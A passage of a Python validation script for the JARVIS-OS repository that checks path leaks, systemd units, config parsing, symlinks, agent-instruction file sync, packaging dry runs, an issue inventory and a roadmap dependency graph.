        qtxt = hud_qml.read_text(encoding="utf-8")
        if 'shellPath("widgets/backend.py")' in qtxt or "shellPath('widgets/backend.py')" in qtxt:
            errors.append("shell/HudPreview.qml uses broken Quickshell.shellPath('widgets/backend.py') instead of '../widgets/backend.py'")
        if "widgets/backend.py" in qtxt and not (repo_root / "widgets/backend.py").is_file():
            errors.append("widgets/backend.py missing for shell/HudPreview.qml")

    for rel, forbidden in (
        ("scripts/mobile_wireless.py", "jarvis_control/phone_control.py"),
        ("scripts/generate_task_event_contract.py", "ui/jarvis_widgets/TaskEventContract.js"),
        ("widgets/backend.py", "ui/JarvisDesktop.qml"),
    ):
        p = repo_root / rel
        if p.is_file() and forbidden in p.read_text(encoding="utf-8", errors="replace"):
            errors.append(f"{rel} still references pre-refactor path {forbidden}")

    persona_rel = repo_root / "scripts/prepare_persona_release.py"
    if persona_rel.is_file():
        ptxt = persona_rel.read_text(encoding="utf-8")
        for legacy in ("voice_layer/", "orchestration/", "jarvis_control/"):
            if legacy in ptxt:
                errors.append(f"scripts/prepare_persona_release.py still contains pre-normalization path {legacy}")

    bin_shell = repo_root / "bin/shell"
    if not bin_shell.exists():
        errors.append("bin/shell missing or dangling symlink")

    return ValidationResult(not errors, errors)


# ---------------------------------------------------------------------------
# F8: Hardcoded Path Leaks, Systemd & Configs
# ---------------------------------------------------------------------------

def validate_no_path_leaks(repo_root: Path, *, include_readmes: bool = True) -> ValidationResult:
    """Check active codebase, root scripts, systemd units, packaging, and instruction docs for /home/g0pi or JARVIS OS path leaks."""
    errors: list[str] = []
    targets = _iter_repo_files(repo_root, ACTIVE_SCAN_DIRS)
    for entry in sorted(repo_root.iterdir(), key=lambda p: p.name):
        if entry.is_file() and not entry.is_symlink() and entry.suffix in (".py", ".sh"):
            targets.append(entry)
    root_docs = ["AGENTS.md", "CLAUDE.md"]
    if include_readmes:
        root_docs.append("README.md")
    for doc_name in root_docs:
        p = repo_root / doc_name
        if p.is_file():
            targets.append(p)
    targets = list(dict.fromkeys(targets))

    for path in targets:
        rel = str(path.relative_to(repo_root))
        if rel == "control/omarchy_guides/PROVENANCE.md":
            continue
        if not include_readmes and rel in ("shell/README.md", "widgets/README.md"):
            continue
        try:
            text = path.read_text(encoding="utf-8")
        except UnicodeDecodeError:
            continue
        for lineno, line in enumerate(text.splitlines(), 1):
            if "/home/g0pi" in line:
                errors.append(f"{rel}:{lineno}: hardcoded '/home/g0pi' leak")
            cleaned = _strip_inline_comment(line)
            if PATH_LEAK_SPACE_RE.search(cleaned):
                errors.append(f"{rel}:{lineno}: space-separated 'JARVIS OS' path leak: {line.strip()[:80]}")

    return ValidationResult(not errors, errors)


def validate_systemd_units(repo_root: Path) -> ValidationResult:
    """Validate systemd/*.service ExecStart, WorkingDirectory, CPUAffinity, and symlink targets."""
    errors: list[str] = []
    systemd_dir = repo_root / "systemd"
    if not systemd_dir.is_dir():
        return ValidationResult(False, ["Missing systemd/ directory"])

    for entry in sorted(systemd_dir.iterdir()):
        if entry.is_symlink() and not entry.exists():
            errors.append(f"Broken systemd symlink: {entry.relative_to(repo_root)}")
            continue
        if entry.suffix != ".service" or entry.is_symlink():
            continue
        txt = entry.read_text(encoding="utf-8")
        rel = str(entry.relative_to(repo_root))
        for line in txt.splitlines():
            if "/home/g0pi" in line or PATH_LEAK_SPACE_RE.search(_strip_inline_comment(line)):
                errors.append(f"{rel}: contains /home/g0pi or JARVIS OS path leak")
                break
        for m in re.finditer(r"^\s*CPUAffinity\s*=\s*(.+)$", txt, re.MULTILINE):
            val = m.group(1).strip()
            # Reject high fixed core ranges like 4-11 that fail on 2-4 core VMs
            if re.search(r"\b[4-9]\s*-|\b\d{2,}\b", val):
                errors.append(f"{rel}: non-portable CPUAffinity={val}")
        for m in re.finditer(r"^\s*ExecStart\s*=\s*(.+)$", txt, re.MULTILINE):
            cmd = m.group(1).strip()
            # Check repo-local bin/ paths if referenced via current/bin, .local/bin, JARVIS-OS/bin, or bin/jarvis*
            bin_match = re.search(
                r"(?:(?:current|\.local|JARVIS-OS)/bin/([a-zA-Z0-9_-]+)|\bbin/(jarvis[a-zA-Z0-9_-]*))",
                cmd,
            )
            if bin_match:
                bin_name = bin_match.group(1) or bin_match.group(2)
                target_bin = repo_root / "bin" / bin_name
                if not target_bin.exists():
                    errors.append(f"{rel}: ExecStart references missing bin/{bin_name}")

    return ValidationResult(not errors, errors)


def validate_configs_and_toml(repo_root: Path) -> ValidationResult:
    """Validate TOML/JSON config templates parse cleanly."""
    errors: list[str] = []
    for rel in ("config.toml.example", "config/config.toml.example"):
        p = repo_root / rel
        if p.is_file():
            try:
                tomllib.loads(p.read_text(encoding="utf-8"))
            except Exception as exc:  # noqa: BLE001 - The validator reports malformed/unreadable repository inputs as findings instead of aborting.
                errors.append(f"{rel}: invalid TOML ({exc})")
    for p in _iter_repo_files(repo_root, ("config", "skill_manifests", "contracts", "widgets", "shell")):
        if p.suffix == ".json":
            try:
                json.loads(p.read_text(encoding="utf-8"))
            except Exception as exc:  # noqa: BLE001 - The validator reports malformed/unreadable repository inputs as findings instead of aborting.
                errors.append(f"{p.relative_to(repo_root)}: invalid JSON ({exc})")
    return ValidationResult(not errors, errors)


# ---------------------------------------------------------------------------
# F9: Repo Hygiene, Symlinks, Attribution, Shell Plugin Consistency
# ---------------------------------------------------------------------------

def validate_no_broken_symlinks(repo_root: Path) -> ValidationResult:
    """Check repository symlinks without descending into generated environments."""
    errors: list[str] = []
    for dirpath, dirnames, filenames in os.walk(repo_root):
        cur = Path(dirpath)
        dirnames[:] = _source_dirs(dirnames, cur == repo_root)
        for name in sorted(filenames + dirnames):
            p = cur / name
            if p.is_symlink() and not p.exists():
                errors.append(f"Broken symlink: {p.relative_to(repo_root)} -> {os.readlink(p)}")
    return ValidationResult(not errors, errors)


REQUIRED_ATTRIBUTION = (
    "JARVIS-OS by JARVIS-OS Contributors, adapted from Founder OS "
    "by Adam M. Adamek (Impact Brussels ASBL)"
)


def validate_agents_claude_sync(repo_root: Path) -> ValidationResult:
    """Verify AGENTS.md and CLAUDE.md are synchronized and identify JARVIS-OS (never CSE-OS)."""
    errors: list[str] = []
    agents = repo_root / "AGENTS.md"
    claude = repo_root / "CLAUDE.md"
    if not agents.is_file():
        errors.append("Missing AGENTS.md")
    if not claude.is_file():
        errors.append("Missing CLAUDE.md")
    if errors:
        return ValidationResult(False, errors)

    atxt = agents.read_text(encoding="utf-8")
    ctxt = claude.read_text(encoding="utf-8")
    for label, txt in (("AGENTS.md", atxt), ("CLAUDE.md", ctxt)):
        if "CSE-OS" in txt or "Founder OS" in txt.replace(REQUIRED_ATTRIBUTION, ""):
            errors.append(f"{label} still contains CSE-OS / Founder OS identity")
        if "/home/g0pi" in txt:
            errors.append(f"{label} still contains /home/g0pi path")
        if "JARVIS-OS" not in txt and "JARVIS OS" not in txt:
            errors.append(f"{label} does not identify JARVIS-OS")

    if atxt.strip() != ctxt.strip():
        errors.append("AGENTS.md and CLAUDE.md are out of sync")

    return ValidationResult(not errors, errors)


ALLOWED_ROOT_MARKDOWN = frozenset({"AGENTS.md", "CLAUDE.md", "README.md"})


def validate_no_stray_root_files(repo_root: Path) -> ValidationResult:
    """Verify no stray AI status/flag files, unexpected root markdown files, or forbidden dirs exist in repo root."""
    errors: list[str] = []
    for entry in sorted(repo_root.iterdir(), key=lambda p: p.name):
        name = entry.name
        if name != name.strip():
            errors.append(f"Root entry has leading/trailing whitespace: {name!r}")
        if name.endswith(".flag"):
            errors.append(f"Stray flag file in repo root: {name!r}")
        if name.strip() in STRAY_ROOT_FILENAMES:
            errors.append(f"Stray AI status/audit file in repo root: {name!r}")
        elif entry.is_file() and name.strip().lower().endswith(".md") and name.strip() not in ALLOWED_ROOT_MARKDOWN:
            errors.append(f"Unexpected root markdown file in repo root: {name!r}")
    if (repo_root / "deadcodes").exists() or (repo_root / "deadcodes").is_symlink():
        errors.append("Removed legacy directory 'deadcodes/' must not exist at repo root")
    if (repo_root / ".agents" / "teamwork").exists() or (repo_root / ".agents" / "teamwork").is_symlink():
        errors.append("Teamwork metadata '.agents/teamwork/' must not exist inside repo root")
    return ValidationResult(not errors, errors)


def validate_shell_plugin_consistency(repo_root: Path) -> ValidationResult:
    """Verify config/omarchy/shell.json plugin IDs resolve consistently to repo plugin manifests."""
    errors: list[str] = []
    shell_json = repo_root / "config/omarchy/shell.json"
    if not shell_json.is_file():
        return ValidationResult(False, ["Missing config/omarchy/shell.json"])
    try:
        cfg = json.loads(shell_json.read_text(encoding="utf-8"))
    except Exception as exc:  # noqa: BLE001 - The validator reports malformed/unreadable repository inputs as findings instead of aborting.
        return ValidationResult(False, [f"Invalid config/omarchy/shell.json: {exc}"])

    # Discover all repo-provided plugin manifests
    manifests: dict[str, list[Path]] = {}
    candidates = [
        repo_root / "widgets/manifest.json",
        *(repo_root / "shell").glob("*/manifest.json"),
        *(repo_root / "config/omarchy/plugins").glob("*/manifest.json"),
    ]
    seen_paths: set[Path] = set()
    for candidate in candidates:
        if candidate.is_file():
            resolved = candidate.resolve()
            if resolved in seen_paths:
                continue
            seen_paths.add(resolved)
            try:
                m = json.loads(candidate.read_text(encoding="utf-8"))
                pid = m.get("id")
                if isinstance(pid, str) and pid:
                    manifests.setdefault(pid, []).append(candidate)
            except Exception as exc:  # noqa: BLE001 - The validator reports malformed/unreadable repository inputs as findings instead of aborting.
                errors.append(f"Invalid manifest {candidate.relative_to(repo_root)}: {exc}")

    # Check every enabled plugin ID in shell.json (not in disabledPlugins) resolves to a repo manifest
    disabled_ids = {
        d for d in cfg.get("disabledPlugins", []) if isinstance(d, str)
    }
    enabled_ids = [
        p.get("id")
        for p in cfg.get("plugins", [])
        if isinstance(p, dict) and isinstance(p.get("id"), str) and p.get("id") not in disabled_ids
    ]
    for pid in enabled_ids:
        if (
            pid in ("jarvis.widgets", "omarchy-jarvis-island", "omarchy-dynamic-island")
            or pid.startswith(("jarvis.", "omarchy-ai."))
        ) and pid not in manifests:
            errors.append(f"config/omarchy/shell.json references enabled plugin '{pid}' with no matching manifest.json in repo")

    # Fail if both shell/island/manifest.json and config/omarchy/plugins/omarchy-dynamic-island/manifest.json exist with conflicting IDs
    island_manifest = repo_root / "shell/island/manifest.json"
    dyn_manifest = repo_root / "config/omarchy/plugins/omarchy-dynamic-island/manifest.json"
    if island_manifest.is_file() and dyn_manifest.is_file():
        try:
            id_a = json.loads(island_manifest.read_text(encoding="utf-8")).get("id")
            id_b = json.loads(dyn_manifest.read_text(encoding="utf-8")).get("id")
            if id_a != id_b:
                errors.append(
                    f"Conflicting island manifest IDs: shell/island/manifest.json has {id_a!r} "
                    f"while config/omarchy/plugins/omarchy-dynamic-island/manifest.json has {id_b!r}"
                )
        except Exception as exc:  # noqa: BLE001 - The validator reports malformed/unreadable repository inputs as findings instead of aborting.
            errors.append(f"Failed comparing island manifest IDs: {exc}")

    if "jarvis.widgets" not in manifests:
        errors.append("widgets/manifest.json missing id 'jarvis.widgets'")

    return ValidationResult(not errors, errors, {"manifests": {k: [str(p.relative_to(repo_root)) for p in v] for k, v in manifests.items()}})


def validate_readme_docs(repo_root: Path) -> ValidationResult:
    """Verify README.md, shell/README.md, and widgets/README.md have no deleted path references."""
    errors: list[str] = []
    for rel in ("README.md", "shell/README.md", "widgets/README.md"):
        p = repo_root / rel
        if not p.is_file():
            continue
        txt = p.read_text(encoding="utf-8")
        if "/home/g0pi" in txt:
            errors.append(f"{rel} contains hardcoded /home/g0pi")
        for deleted in ("shell/drone", "bin/drone", "ui/jarvis_shell", "ui/JarvisHudPreview.qml", "ui/JarvisDesktop.qml"):
            if deleted in txt:
                errors.append(f"{rel} still references deleted path '{deleted}'")
    return ValidationResult(not errors, errors)


# ---------------------------------------------------------------------------
# F10: Packaging, VM & ISO Scripts + Dry-Run
# ---------------------------------------------------------------------------

def validate_bash_syntax(repo_root: Path, rel_paths: list[str] | None = None) -> ValidationResult:
    """Run bash -n on shell scripts across the repository."""
    errors: list[str] = []
    candidates: list[Path] = []
    if rel_paths is not None:
        candidates = [repo_root / r for r in rel_paths if (repo_root / r).exists()]
    else:
        for p in _iter_repo_files(repo_root):
            rel = str(p.relative_to(repo_root))
            if rel.startswith(("tests/", "tests_e2e/")):
                continue
            if p.suffix == ".sh" or rel in (
                "packaging/build-jarvis-de",
                "packaging/PKGBUILD",
                "packaging/jarvis-de",
                "packaging/vm/install-init",
                "packaging/iso/build",
                "packaging/iso/init",
                "packaging/iso/voice/stage",
                "packaging/iso/voice/onboard",
                "packaging/iso/voice/start-setup",
                "packaging/iso/voice/projects",
            ):
                candidates.append(p)
            elif rel.startswith("bin/"):
                try:
                    head = p.read_text(encoding="utf-8", errors="ignore").splitlines()[:1]
                    if head and ("bash" in head[0] or head[0].startswith("#!/bin/sh")):
                        candidates.append(p)
                except OSError:
                    pass

    for p in candidates:
        # packaging/vm/install-init uses #!/bin/busybox sh; check with bash -n or sh -n
        shell_cmd = ["bash", "-n", str(p)]
        proc = subprocess.run(shell_cmd, check=False, capture_output=True, text=True)
        if proc.returncode != 0:
            errors.append(f"{p.relative_to(repo_root)}: bash -n failed: {proc.stderr.strip()}")
    return ValidationResult(not errors, errors, {"checked": len(candidates)})


def validate_python_ast(repo_root: Path, rel_paths: list[str] | None = None) -> ValidationResult:
    """Verify all Python files parse cleanly via ast.parse."""
    errors: list[str] = []
    candidates = (
        [repo_root / r for r in rel_paths if (repo_root / r).is_file()]
        if rel_paths is not None
        else [p for p in _iter_repo_files(repo_root) if p.suffix == ".py"]
    )
    for p in candidates:
        try:
            ast.parse(p.read_text(encoding="utf-8"), filename=str(p))
        except SyntaxError as exc:
            errors.append(f"{p.relative_to(repo_root)}:{exc.lineno}: SyntaxError: {exc.msg}")
    return ValidationResult(not errors, errors, {"checked": len(candidates)})


def validate_packaging_vm_iso(repo_root: Path) -> ValidationResult:
    """Validate packaging/build-jarvis-de, packaging/vm/install-init, and packaging/iso/voice/*."""
    errors: list[str] = []
    build_script = repo_root / "packaging/build-jarvis-de"
    if not build_script.is_file():
        errors.append("Missing packaging/build-jarvis-de")
    else:
        btxt = build_script.read_text(encoding="utf-8")
        if "CSE-OS" in btxt or "Founder OS" in btxt.replace(REQUIRED_ATTRIBUTION, ""):
            errors.append("packaging/build-jarvis-de still writes incorrect project attribution")

    vm_init = repo_root / "packaging/vm/install-init"
    if vm_init.is_file():
        vtxt = vm_init.read_text(encoding="utf-8")
        if "ui/JarvisTheme.qml" in vtxt:
            errors.append("packaging/vm/install-init still references deleted ui/JarvisTheme.qml")

    iso_files = [
        "packaging/iso/voice/stage",
        "packaging/iso/voice/onboard",
        "packaging/iso/voice/start-setup",
        "packaging/iso/voice/projects",
        "packaging/iso/voice/setup.py",
        "packaging/iso/voice/Desktop.qml",
        "packaging/iso/voice/hyprland.lua",
    ]
    for rel in iso_files:
        p = repo_root / rel
        if not p.is_file():
            continue
        txt = p.read_text(encoding="utf-8", errors="replace")
        for legacy in ("upstream/ryoku", "voice_layer", "jarvis_control", "python3.13", "ui/jarvis_shell", "ui/jarvis_widgets", "ui/ada"):
            if legacy in txt:
                errors.append(f"{rel} still references pre-refactor path/runtime '{legacy}'")
        if rel.endswith("setup.py") and ("ui/Desktop.qml" in txt):
            errors.append(f"{rel} still references deleted 'ui/Desktop.qml'")
        if rel.endswith("Desktop.qml") and ('"jarvis_shell"' in txt or "'jarvis_shell'" in txt):
            errors.append(f"{rel} still imports deleted 'jarvis_shell'")

    bash_res = validate_bash_syntax(
        repo_root,
        [
            "packaging/build-jarvis-de",
            "packaging/PKGBUILD",
            "packaging/vm/install-init",
            "packaging/iso/voice/stage",
            "packaging/iso/voice/onboard",
            "packaging/iso/voice/start-setup",
            "packaging/iso/voice/projects",
        ],
    )
    errors.extend(bash_res.errors)
    py_res = validate_python_ast(repo_root, ["packaging/iso/voice/setup.py"])
    errors.extend(py_res.errors)
    return ValidationResult(not errors, errors)


def run_build_jarvis_de_dry_run(repo_root: Path, work_dir: Path) -> ValidationResult:
    """Execute packaging/build-jarvis-de with a shim makepkg in an isolated temp dir and verify jarvis-de-session.tar.gz."""
    build_script = repo_root / "packaging/build-jarvis-de"
    if not build_script.is_file():
        return ValidationResult(False, ["Missing packaging/build-jarvis-de"])

    shim_bin = work_dir / "shim_bin"
    out_dir = work_dir / "pkg_out"
    extract_dir = work_dir / "extracted"
    shim_bin.mkdir(parents=True, exist_ok=True)
    out_dir.mkdir(parents=True, exist_ok=True)
    extract_dir.mkdir(parents=True, exist_ok=True)

    makepkg_shim = shim_bin / "makepkg"
    makepkg_shim.write_text(
        f"""#!/usr/bin/env bash
set -euo pipefail
cp jarvis-de-session.tar.gz "{out_dir}/jarvis-de-session.tar.gz"
cp PKGBUILD "{out_dir}/PKGBUILD"
""",
        encoding="utf-8",
    )
    makepkg_shim.chmod(0o755)

    env = dict(os.environ)
    env["JARVIS_PACKAGE_OUT"] = str(out_dir)
    env["PATH"] = f"{shim_bin}:{env.get('PATH', '')}"

    proc = subprocess.run(
        ["bash", str(build_script), "--nobuild"],
        check=False,
        cwd=repo_root,
        env=env,
        capture_output=True,
        text=True,
        timeout=60,
    )
    errors: list[str] = []
    if proc.returncode != 0:
        errors.append(f"packaging/build-jarvis-de exited {proc.returncode}: {proc.stderr.strip()}")
        return ValidationResult(False, errors)

    tarball = out_dir / "jarvis-de-session.tar.gz"
    if not tarball.is_file():
        return ValidationResult(False, ["build-jarvis-de did not produce jarvis-de-session.tar.gz"])

    untar = subprocess.run(
        ["tar", "-xzf", str(tarball), "-C", str(extract_dir)],
        check=False,
        capture_output=True,
        text=True,
        timeout=30,
    )
    if untar.returncode != 0:
        return ValidationResult(False, [f"Failed extracting jarvis-de-session.tar.gz: {untar.stderr}"])

    session_dir = extract_dir / "session"
    if not session_dir.is_dir():
        return ValidationResult(False, ["Tarball missing session/ root directory"])

    # Check zero un-dereferenced or dangling symlinks inside extracted session/
    for dirpath, dirnames, filenames in os.walk(session_dir):
        cur = Path(dirpath)
        for name in filenames + dirnames:
            p = cur / name
            if p.is_symlink():
                errors.append(
                    f"Un-dereferenced symlink in staged jarvis-de-session.tar.gz: "
                    f"{p.relative_to(session_dir)} -> {os.readlink(p)}"
                )

    attr = session_dir / "ATTRIBUTION.md"
    if not attr.is_file():
        errors.append("Staged session/ATTRIBUTION.md missing")
    else:
        atxt = attr.read_text(encoding="utf-8")
        if "CSE-OS" in atxt or "Founder OS" in atxt.replace(REQUIRED_ATTRIBUTION, ""):
            errors.append("Staged session/ATTRIBUTION.md contains incorrect project attribution")
        if "JARVIS" not in atxt:
            errors.append("Staged session/ATTRIBUTION.md does not mention JARVIS")

    return ValidationResult(not errors, errors)


# ---------------------------------------------------------------------------
# F11: Issue Inventory (docs/ISSUE_INVENTORY.md)
# ---------------------------------------------------------------------------

def _split_issue_blocks(text: str) -> dict[str, str]:
    """Split ISSUE_INVENTORY.md into per-ISS-XX text blocks (headings or table rows)."""
    blocks: dict[str, str] = {}
    heading_pat = re.compile(r"^(#{2,4})\s+.*?\b(ISS-\d{2,})\b.*$", re.MULTILINE)
    # Terminate each ISS-XX block only at non-issue headings of depth <= issue heading level
    boundary_pats = {
        lvl: re.compile(
            rf"^(?:#{{1,{lvl}}}\s+(?!.*\bISS-\d{{2,}}\b)|---\s*\n+\s*#{{1,{lvl}}}\s+(?!.*\bISS-\d{{2,}}\b))",
            re.MULTILINE,
        )
        for lvl in (2, 3, 4)
    }
    matches = list(heading_pat.finditer(text))
    if matches:
        for idx, m in enumerate(matches):
            lvl = len(m.group(1))
            iss_id = m.group(2)
            start = m.start()
            limit = matches[idx + 1].start() if idx + 1 < len(matches) else len(text)
            b = boundary_pats[lvl].search(text, m.end(), limit)
            end = b.start() if b else limit
            blocks[iss_id] = text[start:end]
    # Also parse table rows for any ISS-XX not captured as headings
    for line in text.splitlines():
        if line.lstrip().startswith("|"):
            m = re.search(r"\b(ISS-\d{2,})\b", line)
            if m and m.group(1) not in blocks:
                blocks[m.group(1)] = line
    return blocks


def validate_issue_inventory(repo_root: Path) -> ValidationResult:
    """Validate docs/ISSUE_INVENTORY.md schema, completeness (ISS-01..ISS-24+), and hygiene."""
    inv = repo_root / "docs/ISSUE_INVENTORY.md"
    if not inv.is_file():
        return ValidationResult(False, ["Missing docs/ISSUE_INVENTORY.md"])
    text = inv.read_text(encoding="utf-8")
    if not text.strip():
        return ValidationResult(False, ["docs/ISSUE_INVENTORY.md is empty"])

    errors: list[str] = []
    errors.extend(_find_placeholder_errors(text, "docs/ISSUE_INVENTORY.md"))

    blocks = _split_issue_blocks(text)
    for num in range(1, 25):
        iss_id = f"ISS-{num:02d}"
        if iss_id not in blocks:
            errors.append(f"docs/ISSUE_INVENTORY.md missing baseline issue {iss_id}")

    for iss_id, block in sorted(blocks.items()):
        body = block.split("\n", 1)[1] if block.lstrip().startswith("#") and "\n" in block else block
        if not re.search(r"\b(CRITICAL|HIGH|MEDIUM|LOW)\b", block, re.IGNORECASE):
            errors.append(f"{iss_id}: missing severity (CRITICAL/HIGH/MEDIUM/LOW)")
        if not re.search(r"`[^`\n]+(?:/[^`\n]+|\.py|\.sh|\.qml|\.json|\.toml|\.md|\.service)`", block):
            errors.append(f"{iss_id}: missing backticked affected file path")
        if not re.search(r"(?:observed|evidence|symptom|failure|error)", body, re.IGNORECASE):
            errors.append(f"{iss_id}: missing observed evidence section/field")
        if not re.search(r"(?:fix|fixed|implemented|resolved|remediation|change)", body, re.IGNORECASE):
            errors.append(f"{iss_id}: missing implemented fix section/field")
        if not re.search(r"(?:verif|pytest|exit\s*0|command|output)", body, re.IGNORECASE):
            errors.append(f"{iss_id}: missing verification command/output section/field")

    return ValidationResult(not errors, errors, {"issue_count": len(blocks), "issue_ids": sorted(blocks)})


_LEGACY_PREFIXES = (
    "configs/",
    "ui/",
    "voice_layer/",
    "upstream/",
    "jarvis_control/",
    "jarvis_memory/",
    "departments/",
    "orchestration/",
    "shell/drone/",
    "bin/drone",
)


def _extract_backticked_repo_paths_with_spans(text: str) -> list[tuple[int, str, str, int, int]]:
    """Return list of (lineno, line_text, repo_rel_path, span_start, span_end) from backticked spans."""
    found: list[tuple[int, str, str, int, int]] = []
    all_prefixes = REPO_SUBSYSTEM_PREFIXES + _LEGACY_PREFIXES
    for lineno, line in enumerate(text.splitlines(), 1):
        for m in re.finditer(r"`([^`\n]+)`", line):
            token = m.group(1).strip()
            # Strip trailing :line or :line-line
            clean = re.sub(r":\d+(?:-\d+)?$", "", token)
            if any(clean.startswith(pref) for pref in all_prefixes) or clean in REPO_ROOT_FILES:
                # Ignore globs/braces/placeholders
                if any(ch in clean for ch in ("*", "{", "}", "<", ">", " ")):
                    continue
                found.append((lineno, line, clean, m.start(), m.end()))
    return found


def _extract_backticked_repo_paths(text: str) -> list[tuple[int, str, str]]:
    """Return list of (lineno, line_text, repo_rel_path) from backticked spans in markdown."""
    return [(ln, line, clean) for ln, line, clean, _, _ in _extract_backticked_repo_paths_with_spans(text)]


_HISTORICAL_LINE_RE = re.compile(
    r"\b(?:removed|deleted|renamed|replaced|migrated|moved|refactored|consolidated|"
    r"legacy|obsolete|nonexistent|broken|stray|formerly|old|instead\s+of|absent|purged)\b|"
    r"\b(?:was|missing|deleted)\s+`",
    re.IGNORECASE,
)

_RIGHT_REMOVED_RE = re.compile(
    r"\b(?:subsequently|later|then|eventually|also|permanently|completely)\s+(?:removed|deleted|purged)\b",
    re.IGNORECASE,
)


def _mask_backticks_preserve_len(segment: str) -> str:
    """Replace backticked code spans with equal-length spaces so character indices stay aligned."""
    return re.sub(r"`[^`\n]+`", lambda m: " " * len(m.group(0)), segment)


def _find_prose_arrows(segment: str) -> list[re.Match[str]]:
    """Find `->` or `→` arrows outside backticked code spans."""
    return list(re.finditer(r"->|→", _mask_backticks_preserve_len(segment)))


def _split_table_cells_with_spans(line: str) -> list[tuple[str, int, int]]:
    """For markdown table rows, return [(cell_text, start_col, end_col), ...]; else [(line, 0, len(line))]."""
    if not line.lstrip().startswith("|"):
        return [(line, 0, len(line))]
    cells: list[tuple[str, int, int]] = []
    pos = 0
    for part in line.split("|"):
        end = pos + len(part)
        cells.append((part, pos, end))
        pos = end + 1
    return cells


def _segment_for_span(line: str, span_start: int) -> str:
    """For markdown table rows, return only the cell containing span_start; else the full line."""
    for part, _, end in _split_table_cells_with_spans(line):
        if span_start <= end:
            return part
    return line


def validate_issue_inventory_traceability(repo_root: Path) -> ValidationResult:
    """Verify active repo paths cited in docs/ISSUE_INVENTORY.md exist on disk."""
    inv = repo_root / "docs/ISSUE_INVENTORY.md"
    if not inv.is_file():
        return ValidationResult(False, ["Missing docs/ISSUE_INVENTORY.md"])
    text = inv.read_text(encoding="utf-8")
    errors: list[str] = []
    checked = 0
    for lineno, line, rel, span_start, span_end in _extract_backticked_repo_paths_with_spans(text):
        segment = _segment_for_span(line, span_start)
        # Adjust span offsets relative to segment if table row was split
        if segment is not line:
            seg_offset = line.find(segment)
            rel_end = span_end - seg_offset
        else:
            rel_end = span_end

        arrows = _find_prose_arrows(segment)
        if arrows:
            # Left of an arrow is historical source (A in A -> B); right of last arrow is active target B
            if rel_end <= arrows[-1].start():
                is_historical = True
            else:
                rhs_prose = re.sub(r"`[^`\n]+`", " ", segment[arrows[-1].end():])
                is_historical = bool(_RIGHT_REMOVED_RE.search(rhs_prose)) and not any(
                    rel.startswith(p) for p in _LEGACY_PREFIXES
                )
        else:
            seg_prose = re.sub(r"`[^`\n]+`", "``", segment)
            is_historical = bool(_HISTORICAL_LINE_RE.search(seg_prose))

        target = repo_root / rel
        if not is_historical:
            checked += 1
            if not target.exists():
                errors.append(f"docs/ISSUE_INVENTORY.md:{lineno}: cited active path does not exist: {rel}")
    return ValidationResult(not errors, errors, {"active_paths_checked": checked})


# ---------------------------------------------------------------------------
# F12: Roadmap Rubric, Acyclic DAG & Traceability
# ---------------------------------------------------------------------------

def _normalize_phase_id(token: str) -> str:
    """Normalize 'P0', 'p1', 'Phase 0', 'phase  2' consistently to 'Phase N'."""
    m = re.fullmatch(r"(?:phase\s*|p)(\d+)", token.strip(), re.IGNORECASE)
    if m:
        return f"Phase {int(m.group(1))}"
    return re.sub(r"\s+", " ", token.strip()).title()


def parse_roadmap_phases(text: str) -> list[dict[str, Any]]:
    """Parse phase sections from docs/OMARCHY_TO_JARVIS_ISO_ROADMAP.md."""
    phases: list[dict[str, Any]] = []
    # Match only true phase-definition headings like "## Phase 0: ...", "### P1 — ..." (never "#### Details for Phase 1" or "### Phase 0–4 Summary")
    heading_pat = re.compile(
        r"^#{2,4}\s+(Phase\s+\d+|P\d+)\b(?!\s*[-–—]\s*\d)(?:\s*[:—-]|\s+[^\d\s]|\s*$)[^\n]*$",
        re.MULTILINE | re.IGNORECASE,
    )
    matches = list(heading_pat.finditer(text))
    for idx, m in enumerate(matches):
        raw_id = _normalize_phase_id(m.group(1))
        start = m.start()
        end = matches[idx + 1].start() if idx + 1 < len(matches) else len(text)
        block = text[start:end]

        deps: list[str] = []
        has_dep_field = False
        has_invalid_deps = False
        invalid_deps_raw = ""
        dep_line = re.search(
            r"(?:^\s*(?:[-*]\s*)?(?:\*\*)?(?:Dependencies|Prerequisites?)\s*(?::\*\*|\*\*\s*:|:)|\*\*(?:Dependencies|Prerequisites?)\s*:\*\*)[ \t]*([^\n]+)$",
            block,
            re.MULTILINE | re.IGNORECASE,
        )
        if dep_line:
            dep_val = re.split(r"\s+\*\*[A-Za-z][^*\n]*:\*\*", dep_line.group(1).strip(), maxsplit=1)[0].strip()
            if re.fullmatch(r"(?:none|n/a|-|—|`none`)\.?", dep_val, re.IGNORECASE):
                has_dep_field = True
            elif (
                dep_val
                and not re.match(r"^\*\*[A-Za-z][^*\n]*(?::\*\*|\*\*\s*:)", dep_val)
                and not re.match(r"^\*\*[A-Za-z][^*\n]*\*\*[\s.,;:!?]*$", dep_val)
                and dep_val.strip("* \t`-_—.,;:!?")
            ):
                has_dep_field = True
                deps = [
                    _normalize_phase_id(d)
                    for d in re.findall(r"\b(?:Phase\s*\d+|P\d+)\b", dep_val, re.IGNORECASE)
                ]
                if not deps:
                    has_invalid_deps = True
                    invalid_deps_raw = dep_val

        ver_match = re.search(
            r"^\s*(?:[-*]\s*)?(?:\*\*)?(?:Verification(?:\s+Criteria)?|Exit\s+Criteria|Done\s+when)\s*(?::\*\*|\*\*\s*:|:)[ \t]*([^\n]+)$",
            block,
            re.MULTILINE | re.IGNORECASE,
        )
        verification = ""
        if ver_match:
            ver_val = re.split(r"\s+\*\*[A-Za-z][^*\n]*:\*\*", ver_match.group(1).strip(), maxsplit=1)[0].strip()
            if (
                ver_val
                and not re.match(r"^\*\*[A-Za-z][^*\n]*(?::\*\*|\*\*\s*:)", ver_val)
                and not re.match(r"^\*\*[A-Za-z][^*\n]*\*\*[\s.,;:!?]*$", ver_val)
                and ver_val.strip("* \t`-_—.,;:!?")
            ):
                verification = ver_val
        phases.append({
            "id": raw_id,
            "dependencies": deps,
            "has_dependencies_field": has_dep_field,
            "has_invalid_dependencies": has_invalid_deps,
            "invalid_dependencies_raw": invalid_deps_raw,
            "verification": verification,
            "block": block,
        })
    return phases


def check_acyclic_dag(phases: list[dict[str, Any]]) -> tuple[list[str], list[str]]:
    """Run Kahn's topological sort on parsed roadmap phases. Returns (topo_order, errors)."""
    errors: list[str] = []
    seen_ids: set[str] = set()
    duplicate_ids: list[str] = []
    for p in phases:
        pid = p["id"]
        if pid in seen_ids and pid not in duplicate_ids:
            duplicate_ids.append(pid)
        seen_ids.add(pid)
    for pid in duplicate_ids:
        errors.append(f"{pid}: duplicate phase declaration")

    id_set = {p["id"] for p in phases}
    indegree: dict[str, int] = {p["id"]: 0 for p in phases}
